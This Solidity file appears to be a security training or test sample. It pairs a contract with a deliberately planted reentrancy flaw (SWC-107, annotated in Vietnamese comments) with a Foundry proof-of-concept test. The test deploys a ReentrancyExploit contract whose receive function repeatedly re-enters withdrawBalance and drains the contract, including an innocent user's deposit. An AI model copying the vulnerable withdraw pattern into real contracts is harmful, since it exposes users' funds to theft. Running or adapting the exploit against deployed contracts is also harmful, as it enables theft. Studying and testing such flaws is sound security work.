// SPDX-License-Identifier: MIT
pragma solidity 0.8.23;

contract Reentrance {
    mapping (address => uint256) public userBalance;
   
    function getBalance(address u) public view returns (uint256) {
        return userBalance[u];
    }

    function addToBalance() public payable {
        userBalance[msg.sender] += msg.value;
    }   

    // =========================================================================
    // LỖ HỔNG CHÍ MẠNG: REENTRANCY (SWC-107) 
    // =========================================================================
    function withdrawBalance() public {
        // ĐIỂM YẾU CHÍ MẠNG: Thực hiện lệnh call chuyển toàn bộ số dư đi trước
        // khi trừ số dư của người dùng về 0 trên sổ cái.
        (bool success, ) = msg.sender.call{value: userBalance[msg.sender]}("");
        if (!success) {
            revert("Transfer failed");
        }
        
        // Dòng cập nhật trạng thái bị chậm trễ -> Tạo cơ hội cho Hacker re-enter liên tục
        userBalance[msg.sender] = 0;
    }   
   
    receive() external payable {}
}



// Mô tả ngữ cảnh:
// Reentrancy vulnerability in withdrawBalance function. To exploit this successfully in the test, you must fund the Reentrance contract with some initial ether from an innocent user first (e.g., using vm.deal or another user calling addToBalance), so that when the exploit contract performs re-entrancy, there is remaining contract balance to be drained.


// POC

//pragma solidity ^0.8.23;

import '../src/Vulnerable.sol';
import "forge-std/Test.sol";

contract ExploitTest is Test {
    Reentrance vulnerableContract;
    address attacker;
    address innocentUser;

    function setUp() public {
        vulnerableContract = new Reentrance();
        attacker = address(0x1337);
        innocentUser = address(0x1234);
        vm.deal(innocentUser, 1 ether);
        vm.prank(innocentUser);
        vulnerableContract.addToBalance{value: 1 ether}();
    }

    function testExploit() public {
        // Fund the attacker
        vm.deal(attacker, 1 ether);

        // Make the attacker call the vulnerable contract
        vm.prank(attacker);
        vulnerableContract.addToBalance{value: 0.1 ether}();

        // Initial balance of vulnerable contract
        assertEq(address(vulnerableContract).balance, 1.1 ether);

        // Perform reentrancy attack
        // Create a contract that will reenter the vulnerable contract
        ReentrancyExploit exploit = new ReentrancyExploit(payable(address(vulnerableContract)));
        vm.prank(attacker);
        exploit.attack{value: 0.1 ether}();

        // Check if attacker was able to drain the contract
        assertEq(address(vulnerableContract).balance, 0);
    }
}

contract ReentrancyExploit {
    Reentrance public vulnerableContract;

    constructor(address payable _vulnerableContract) {
        vulnerableContract = Reentrance(_vulnerableContract);
    }

    function attack() public payable {
        vulnerableContract.addToBalance{value: msg.value}();
        vulnerableContract.withdrawBalance();
    }

    receive() external payable {
        if (address(vulnerableContract).balance > 0) {
            vulnerableContract.withdrawBalance();
        }
    }
}
